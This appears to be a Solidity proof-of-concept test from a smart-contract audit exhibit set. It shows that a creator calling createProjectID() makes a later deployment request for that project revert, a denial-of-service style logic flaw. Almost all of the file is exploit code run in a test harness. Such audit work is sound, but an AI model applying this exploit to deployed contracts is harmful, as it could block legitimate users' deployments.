// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_110_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address creator = address(0xB0B);
        vm.deal(creator, 1 ether);
        _attacker(creator);

        // Before: arbitrary non-existent projectId is accepted and used.
        vm.prank(creator);
        bool okBefore = _probe(
            "deployAfterCreateProject",
            address(blueprint),
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                keccak256("arbitrary-project"),
                "proposal-1",
                "https://example.com"
            )
        );
        assertTrue(okBefore, "before probe failed");

        // Attack: creator creates a project via createProjectID().
        vm.prank(creator);
        bytes32 pid = blueprint.createProjectID();

        // After: fresh deployment request for that project reverts.
        vm.prank(creator);
        bool okAfter = _probe(
            "deployAfterCreateProject",
            address(blueprint),
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                pid,
                "proposal-2",
                "https://example.com"
            )
        );
        assertFalse(okAfter, "after probe should revert");
    }
}
